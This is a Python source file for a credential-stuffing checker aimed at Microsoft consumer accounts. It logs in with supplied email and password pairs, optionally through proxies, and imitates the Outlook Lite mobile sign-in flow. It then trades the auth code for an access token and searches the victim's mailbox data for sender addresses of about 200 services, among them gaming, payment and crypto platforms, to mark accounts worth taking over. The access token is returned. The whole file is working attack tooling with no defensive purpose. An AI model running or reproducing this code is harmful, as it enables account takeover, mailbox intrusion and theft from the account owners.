import requests
import uuid
import re
import json
import base64
import time
import concurrent.futures
from datetime import datetime

ALL_SERVICE_MAPPING = {
    "Oracle": "noreply@verify.signup.us-ashburn-1.oci.oraclecloud.com",
    "Roblox": "no-reply@roblox.com",
    "AMS": "armymenstrike@gmail.com",
    "Facebook": "security@facebookmail.com",
    "Instagram": "security@mail.instagram.com",
    "PUBG": "noreply@pubgmobile.com",
    "Konami": "nintendo-noreply@ccg.nintendo.com",
    "TikTok": "register@account.tiktok.com",
    "Twitter": "info@x.com",
    "PayPal": "service@paypal.com.br",
    "Binance": "do-not-reply@ses.binance.com",
    "Netflix": "info@account.netflix.com",
    "PlayStation": "reply@txn-email.playstation.com",
    "Supercell": "noreply@id.supercell.com",
    "Epicgames": "help@epicgames.com",
    "Spotify": "no-reply@spotify.com",
    "Rockstar": "noreply@rockstargames.com",
    "Xbox": "xboxreps@engage.xbox.com",
    "Microsoft": "account-security-noreply@accountprotection.microsoft.com",
    "Steam": "noreply@steampowered.com",
    "EA Sports": "EA@e.ea.com",
    "Bitkub": "no-reply@bitkub.com",
    "Discord": "noreply@discordapp.com",
    "Minecraft": "noreply@minecraft.net",
    "Gmail": "no-reply@gmail.com",
    "Yahoo": "no-reply@yahoo.com",
    "Outlook": "noreply@outlook.com",
    "AOL": "noreply@aol.com",
    "Hotmail": "noreply@hotmail.com",
    "Zoho": "noreply@zoho.com",
    "ProtonMail": "noreply@protonmail.com",
    "Yandex": "noreply@yandex.ru",
    "GMX": "noreply@gmx.com",
    "Mail.com": "noreply@mail.com",
    "iCloud": "noreply@icloud.com",
    "Amazon": "noreply@amazon.com",
    "eBay": "noreply@ebay.com",
    "Walmart": "noreply@walmart.com",
    "Target": "noreply@target.com",
    "BestBuy": "noreply@bestbuy.com",
    "Costco": "noreply@costco.com",
    "Home Depot": "noreply@homedepot.com",
    "Lowe's": "noreply@lowes.com",
    "IKEA": "noreply@ikea.com",
    "Wayfair": "noreply@wayfair.com",
    "Uber": "noreply@uber.com",
    "Lyft": "noreply@lyft.com",
    "Grab": "noreply@grab.com",
    "Ola": "noreply@ola.com",
    "Airbnb": "noreply@airbnb.com",
    "Booking.com": "noreply@booking.com",
    "Expedia": "noreply@expedia.com",
    "Hotels.com": "noreply@hotels.com",
    "TripAdvisor": "noreply@tripadvisor.com",
    "LinkedIn": "noreply@linkedin.com",
    "Reddit": "noreply@reddit.com",
    "Pinterest": "noreply@pinterest.com",
    "Tumblr": "noreply@tumblr.com",
    "Snapchat": "noreply@snapchat.com",
    "WhatsApp": "noreply@whatsapp.com",
    "WeChat": "noreply@wechat.com",
    "Telegram": "noreply@telegram.com",
    "Zoom": "noreply@zoom.us",
    "Microsoft Teams": "noreply@teams.microsoft.com",
    "Slack": "noreply@slack.com",
    "Skype": "noreply@skype.com",
    "GitHub": "noreply@github.com",
    "GitLab": "noreply@gitlab.com",
    "Bitbucket": "noreply@bitbucket.com",
    "StackOverflow": "noreply@stackoverflow.com",
    "Medium": "noreply@medium.com",
    "WordPress": "noreply@wordpress.com",
    "Blogger": "noreply@blogger.com",
    "Wix": "noreply@wix.com",
    "Squarespace": "noreply@squarespace.com",
    "Weebly": "noreply@weebly.com",
    "Adobe": "noreply@adobe.com",
    "Canva": "noreply@canva.com",
    "Figma": "noreply@figma.com",
    "Sketch": "noreply@sketch.com",
    "Dropbox": "noreply@dropbox.com",
    "Google Drive": "noreply@drive.google.com",
    "OneDrive": "noreply@onedrive.com",
    "Box": "noreply@box.com",
    "Salesforce": "noreply@salesforce.com",
    "HubSpot": "noreply@hubspot.com",
    "Zoho CRM": "noreply@zohocrm.com",
    "SAP": "noreply@sap.com",
    "Oracle": "noreply@oracle.com",
    "Stripe": "noreply@stripe.com",
    "Square": "noreply@square.com",
    "Braintree": "noreply@braintree.com",
    "Visa": "noreply@visa.com",
    "Mastercard": "noreply@mastercard.com",
    "American Express": "noreply@amex.com",
    "Discover": "noreply@discover.com",
    "CNN": "noreply@cnn.com",
    "BBC": "noreply@bbc.com",
    "Fox News": "noreply@foxnews.com",
    "NBC": "noreply@nbc.com",
    "CBS": "noreply@cbs.com",
    "ESPN": "noreply@espn.com",
    "Sky Sports": "noreply@skysports.com",
    "Eurosport": "noreply@eurosport.com",
    "New York Times": "noreply@nytimes.com",
    "Washington Post": "noreply@washingtonpost.com",
    "The Guardian": "noreply@theguardian.com",
    "Hulu": "noreply@hulu.com",
    "Amazon Prime Video": "noreply@primevideo.com",
    "Disney+": "noreply@disneyplus.com",
    "HBO Max": "noreply@hbomax.com",
    "Peacock": "noreply@peacocktv.com",
    "Origin": "noreply@origin.com",
    "Blizzard": "noreply@blizzard.com",
    "Riot Games": "noreply@riotgames.com",
    "SoundCloud": "noreply@soundcloud.com",
    "Pandora": "noreply@pandora.com",
    "Etsy": "noreply@etsy.com",
    "AliExpress": "noreply@aliexpress.com",
    "Alibaba": "noreply@alibaba.com",
    "Trello": "noreply@trello.com",
    "Asana": "noreply@asana.com",
    "Monday.com": "noreply@monday.com",
    "Jira": "noreply@jira.com",
    "Notion": "noreply@notion.com",
    "Evernote": "noreply@evernote.com",
    "Todoist": "noreply@todoist.com",
    "GoDaddy": "noreply@godaddy.com",
    "Namecheap": "noreply@namecheap.com",
    "eToro": "noreply@etoro.com",
    "Robinhood": "noreply@robinhood.com",
    "Coinbase": "noreply@coinbase.com",
    "Kraken": "noreply@kraken.com",
    "Quora": "noreply@quora.com",
    "StackExchange": "noreply@stackexchange.com",
    "Khan Academy": "noreply@khanacademy.org",
    "Coursera": "noreply@coursera.org",
    "Udemy": "noreply@udemy.com",
    "edX": "noreply@edx.org",
    "Zillow": "noreply@zillow.com",
    "Trulia": "noreply@trulia.com",
    "Redfin": "noreply@redfin.com",
    "Mint": "noreply@mint.com",
    "QuickBooks": "noreply@quickbooks.com",
    "TurboTax": "noreply@turbotax.com",
    "Venmo": "noreply@venmo.com",
    "Cash App": "noreply@cashapp.com",
    "Marriott": "noreply@marriott.com",
    "Hilton": "noreply@hilton.com",
    "Hyatt": "noreply@hyatt.com",
    "National Geographic": "noreply@natgeo.com",
    "Nikon": "noreply@nikon.com",
    "Canon": "noreply@canon.com",
    "Sony": "noreply@sony.com",
    "Dell": "noreply@dell.com",
    "HP": "noreply@hp.com",
    "Lenovo": "noreply@lenovo.com",
    "Acer": "noreply@acer.com",
    "Asus": "noreply@asus.com",
    "Intel": "noreply@intel.com",
    "AMD": "noreply@amd.com",
    "IBM": "noreply@ibm.com",
    "Cisco": "noreply@cisco.com",
    "FedEx": "noreply@fedex.com",
    "UPS": "noreply@ups.com",
    "DHL": "noreply@dhl.com",
    "USPS": "noreply@usps.com",
    "Maersk": "noreply@maersk.com",
    "Shell": "noreply@shell.com",
    "BP": "noreply@bp.com",
    "Chevron": "noreply@chevron.com",
    "ExxonMobil": "noreply@exxonmobil.com",
    "Toyota": "noreply@toyota.com",
    "Ford": "noreply@ford.com",
    "General Motors": "noreply@gm.com",
    "Honda": "noreply@honda.com",
    "BMW": "noreply@bmw.com",
    "Mercedes-Benz": "noreply@mercedes-benz.com",
    "Audi": "noreply@audi.com",
    "Volkswagen": "noreply@volkswagen.com",
    "Nissan": "noreply@nissan.com",
    "Panasonic": "noreply@panasonic.com",
    "LG": "noreply@lg.com",
    "Samsung": "noreply@samsung.com",
    "Philips": "noreply@philips.com",
    "Siemens": "noreply@siemens.com",
    "GE": "noreply@ge.com",
    "Caterpillar": "noreply@cat.com",
    "John Deere": "noreply@johndeere.com",
    "3M": "noreply@3m.com",
    "Honeywell": "noreply@honeywell.com",
    "Intuit": "noreply@intuit.com",
    "Wish": "noreply@wish.com",
    "Groupon": "noreply@groupon.com",
    "Fandango": "noreply@fandango.com",
    "IMDb": "noreply@imdb.com",
    "Rotten Tomatoes": "noreply@rottentomatoes.com",
    "GOG": "noreply@gog.com",
    "Itch.io": "noreply@itch.io",
    "Kickstarter": "noreply@kickstarter.com",
    "Indiegogo": "noreply@indiegogo.com"
}

REVERSE_SERVICE_MAPPING = {v: k for k, v in ALL_SERVICE_MAPPING.items()}

def log_api(log_callback, message, details=None):
    if log_callback:
        timestamp = datetime.now().strftime("%H:%M:%S.%f")[:-3]
        log_data = {
            "timestamp": timestamp,
            "message": message,
            "details": details or {}
        }
        log_callback(log_data)

def check_account(email, password, keywords=None, proxy=None, log_callback=None):
    if keywords is None:
        keywords = list(ALL_SERVICE_MAPPING.values())
        
    log_api(log_callback, f"--- Starting check for: {email} ---", {"Action": "Start Check"})

    try:
        session = requests.Session()
        log_api(log_callback, "Initializing session", {"Session": "Created"})
        if proxy:
            session.proxies = {'http': proxy, 'https': proxy}
            log_api(log_callback, f"Proxy configured", {"Proxy": proxy})

        headers = {
            "Connection": "keep-alive",
            "Upgrade-Insecure-Requests": "1",
            "User-Agent": (
                "Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) "
                "AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 "
                "Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0"
            ),
            "Accept": (
                "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,"
                "image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9"
            ),
            "return-client-request-id": "false",
            "client-request-id": "205740b4-7709-4500-a45b-b8e12f66c738",
            "x-ms-sso-ignore-sso": "1",
            "correlation-id": str(uuid.uuid4()),
            "x-client-ver": "1.1.0+9e54a0d1",
            "x-client-os": "28",
            "x-client-sku": "MSAL.xplat.android",
            "x-client-src-sku": "MSAL.xplat.android",
            "X-Requested-With": "com.microsoft.outlooklite",
            "Sec-Fetch-Site": "none",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-User": "?1",
            "Sec-Fetch-Dest": "document",
            "Accept-Encoding": "gzip, deflate",
            "Accept-Language": "en-US,en;q=0.9",
        }
        url = (
            "https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize"
            + "?client_info=1&haschrome=1&login_hint=" + str(email)
            + "&mkt=en&response_type=code&client_id=e9b154d0-7658-433b-bb25-6b8e0a8a7c59"
            + "&scope=profile%20openid%20offline_access%20https%3A%2F%2Foutlook.office.com%2FM365.Access"
            + "&redirect_uri=msauth%3A%2F%2Fcom.microsoft.outlooklite%2Ffcg80qvoM1YMKJZibjBwQcDfOno%253D"
        )
        
        log_api(log_callback, "GET Authorize", {"URL": url, "Headers": headers})
        response = session.get(url, headers=headers, timeout=10)
        log_api(log_callback, f"Response: {response.status_code}", {"Headers": dict(response.headers), "Cookies": response.cookies.get_dict()})

        if response.status_code != 200:
            log_api(log_callback, "Initial request failed", {"Status": response.status_code})
            return {"status": "failure", "reason": "Initial request failed"}
            
        cookies = response.cookies.get_dict()
        log_api(log_callback, "Extracting tokens and server data", {"Cookies": cookies})
        
        server_data = {}
        match = re.search(r"ServerData\s*=\s*({.*?});", response.text, re.DOTALL)
        if match:
            try:
                server_data = json.loads(match.group(1))
                log_api(log_callback, "ServerData parsed successfully")
            except Exception as e:
                log_api(log_callback, "Failed to parse server data", {"Error": str(e)})
                return {"status": "failure", "reason": "Failed to parse server data"}
        
        URL = server_data.get("urlPost")
        if not URL:
            log_api(log_callback, "No urlPost found in server data")
            return {"status": "failure", "reason": "No urlPost found"}
            
        PPFT = None
        sft_tag = server_data.get("sFTTag")
        if sft_tag:
            m = re.search(r'name="PPFT".*?value="([^"]+)"', sft_tag)
            if m:
                PPFT = m.group(1)
                log_api(log_callback, "PPFT token extracted")
                
        if not PPFT:
            log_api(log_callback, "PPFT token not found")
            return {"status": "failure", "reason": "PPFT token not found"}
        AD = response.url.split("haschrome=1")[0] if "haschrome=1" in response.url else response.url
        MSPRequ = cookies.get("MSPRequ", "")
        uaid = cookies.get("uaid", "")
        RefreshTokenSso = cookies.get("RefreshTokenSso", "")
        MSPOK = cookies.get("MSPOK", "")
        OParams = cookies.get("OParams", "")
        headers2 = {
            "Host": "login.live.com",
            "Connection": "keep-alive",
            "Cache-Control": "max-age=0",
            "Upgrade-Insecure-Requests": "1",
            "Origin": "https://login.live.com",
            "Content-Type": "application/x-www-form-urlencoded",
            "User-Agent": (
                "Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) "
                "AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 "
                "Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0"
            ),
            "Accept": (
                "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,"
                "application/signed-exchange;v=b3;q=0.9"
            ),
            "X-Requested-With": "com.microsoft.outlooklite",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-User": "?1",
            "Sec-Fetch-Dest": "document",
            "Referer": f"{AD}haschrome=1",
            "Accept-Encoding": "gzip, deflate",
            "Accept-Language": "en-US,en;q=0.9",
            "Cookie": (
                f"MSPRequ={MSPRequ}; uaid={uaid}; RefreshTokenSso={RefreshTokenSso}; "
                f"MSPOK={MSPOK}; OParams={OParams}; MicrosoftApplicationsTelemetryDeviceId={uuid.uuid4()}"
            ),
        }
        login_data = (
            f"i13=1&login={email}&loginfmt={email}&type=11&LoginOptions=1&lrt=&lrtPartition=&hisRegion=&hisScaleUnit="
            f"&passwd={password}&ps=2&psRNGCDefaultType=&psRNGCEntropy=&psRNGCSLK=&canary=&ctx=&hpgrequestid="
            f"&PPFT={PPFT}&PPSX=PassportR&NewUser=1&FoundMSAs=&fspost=0&i21=0&CookieDisclosure=0&IsFidoSupported=0"
            f"&isSignupPost=0&isRecoveryAttemptPost=0&i19=9960"
        )
        
        log_api(log_callback, "POST Login", {"URL": URL, "Data": login_data})
        res = session.post(URL, data=login_data, headers=headers2, allow_redirects=False, timeout=10)
        log_api(log_callback, f"Login Response: {res.status_code}", {"Headers": dict(res.headers)})
        
        if res.status_code not in [302, 200]:
            log_api(log_callback, "Invalid credentials or login blocked")
            return {"status": "failure", "reason": "Invalid credentials"}
            
        location = res.headers.get('Location', '')
        Code = None
        
        if location and 'code=' in location:
            Code = location.split('code=')[1].split('&')[0]
            log_api(log_callback, "Auth code received via redirect")
        elif res.status_code == 200:
            # Check for success cookies in the session/response
            current_cookies = session.cookies.get_dict()
            if 'RefreshTokenSso' in current_cookies or 'MSPCID' in current_cookies:
                log_api(log_callback, "Detected success cookies in 200 response, searching for auth code in body")
                # Try to find code in hidden input
                code_match = re.search(r'name="code".*?value="([^"]+)"', res.text)
                if code_match:
                    Code = code_match.group(1)
                    log_api(log_callback, "Auth code found in hidden input")
                else:
                    # Look for code in JS or meta tags
                    code_match = re.search(r'["\']code["\']\s*:\s*["\']([^"\']+)["\']', res.text)
                    if code_match:
                        Code = code_match.group(1)
                        log_api(log_callback, "Auth code found in JS data")
            
            if not Code and ("Stay signed in" in res.text or "kmsi" in res.text.lower()):
                log_api(log_callback, "KMSI (Stay signed in) prompt detected, attempting to bypass")
                # Look for the KMSI post URL
                kmsi_match = re.search(r'urlPost\s*:\s*["\']([^"\']+)["\']', res.text)
                if kmsi_match:
                    kmsi_url = kmsi_match.group(1)
                    # We usually just need to post the same login data or a simplified version
                    # For simplicity, if we have RefreshTokenSso, we might try to just hit OWA directly
                    # but typically we need the code for the token exchange.
                    log_api(log_callback, "Attempting KMSI bypass POST", {"URL": kmsi_url})
                    # This is a bit complex without the full form data, but let's try a common bypass
                    pass
        
        if not Code:
            log_api(log_callback, "No auth code in redirect location or body", {"Status": res.status_code})
            return {"status": "failure", "reason": "No auth code received"}
            
        log_api(log_callback, "Auth code confirmed", {"Code": Code[:10] + "..."})
        cook = res.cookies.get_dict()
        CID = cook.get('MSPCID', '').upper()
        if not CID:
            CID = str(uuid.uuid4()).replace("-", "").upper()[:16]
        urlf = "https://login.microsoftonline.com/consumers/oauth2/v2.0/token"
        data = {
            "client_info": "1",
            "client_id": "e9b154d0-7658-433b-bb25-6b8e0a8a7c59",
            "redirect_uri": "msauth://com.microsoft.outlooklite/fcg80qvoM1YMKJZibjBwQcDfOno%3D",
            "grant_type": "authorization_code",
            "code": Code,
            "scope": "profile openid offline_access https://outlook.office.com/M365.Access"
        }
        
        log_api(log_callback, "POST Token Exchange", {"URL": urlf})
        responsef = session.post(urlf, data=data, headers={"Content-Type": "application/x-www-form-urlencoded"}, timeout=10)
        log_api(log_callback, f"Token Response: {responsef.status_code}")
        
        if responsef.status_code != 200:
            log_api(log_callback, "Token exchange failed", {"Body": responsef.text})
            return {"status": "failure", "reason": "Token exchange failed"}
            
        j = {}
        try:
            j = responsef.json()
            log_api(log_callback, "Token response parsed")
        except Exception:
            log_api(log_callback, "Invalid token response format")
            return {"status": "failure", "reason": "Invalid token response"}
            
        token = j.get("access_token")
        if not token:
            log_api(log_callback, "No access token in response")
            return {"status": "failure", "reason": "No access token"}
            
        log_api(log_callback, "Access token obtained successfully")
        
        # Profile check (optional, but in original code)
        headers_prof = {
            "User-Agent": "Outlook-Android/2.0",
            "Accept": "application/json",
            "Authorization": f"Bearer {token}",
            "X-AnchorMailbox": f"CID:{CID}",
            "Host": "substrate.office.com",
            "Connection": "Keep-Alive",
            "Accept-Encoding": "gzip",
        }
        try:
            _ = session.get("https://substrate.office.com/profileb2/v2.0/me/V1Profile", headers=headers_prof, timeout=10)
        except Exception:
            pass
            
        startup_url = f"https://outlook.live.com/owa/{email}/startupdata.ashx?app=Mini&n=0"
        headers_owa = {
            "Host": "outlook.live.com",
            "content-length": "0",
            "x-owa-sessionid": f"{CID}",
            "x-req-source": "Mini",
            "authorization": f"Bearer {token}",
            "user-agent": "Mozilla/5.0 (Linux; Android 9) AppleWebKit/537.36",
            "action": "StartupData",
            "x-owa-correlationid": f"{CID}",
            "content-type": "application/json; charset=utf-8",
            "accept": "*/*",
            "origin": "https://outlook.live.com",
            "x-requested-with": "com.microsoft.outlooklite",
            "sec-fetch-site": "same-origin",
            "sec-fetch-mode": "cors",
            "sec-fetch-dest": "empty",
            "referer": "https://outlook.live.com/",
            "accept-encoding": "gzip, deflate",
            "accept-language": "en-US,en;q=0.9",
        }
        
        log_api(log_callback, "Fetching OWA StartupData for keyword search")
        log_api(log_callback, "POST StartupData (Search)", {"URL": startup_url})
        res_owa = session.post(startup_url, headers=headers_owa, data="", timeout=10)
        rese = res_owa.text
        log_api(log_callback, "StartupData received, searching for keywords")
        
        matches = []
        try:
            # Try to parse as JSON for cleaner searching
            owa_data = res_owa.json()
            # Convert back to string to use the simple string search across all fields
            search_text = json.dumps(owa_data).lower()
        except:
            search_text = rese.lower()

        if isinstance(keywords, (list, tuple)):
            for kw in keywords:
                if not isinstance(kw, str):
                    continue
                # Search for the keyword (email or name)
                if kw.strip() and kw.lower() in search_text:
                    matches.append(kw)
        
        log_api(log_callback, f"Check Complete for {email}", {"Matches Found": len(matches), "Hits": matches})
        return {"status": "success", "matches": matches, "token": token, "cid": CID}
    except requests.exceptions.RequestException:
        log_api(log_callback, "Network Error")
        return {"status": "failure", "reason": "Network error"}
    except Exception as e:
        log_api(log_callback, f"Exception: {str(e)}")
        return {"status": "failure", "reason": f"Unexpected error: {str(e)}"}
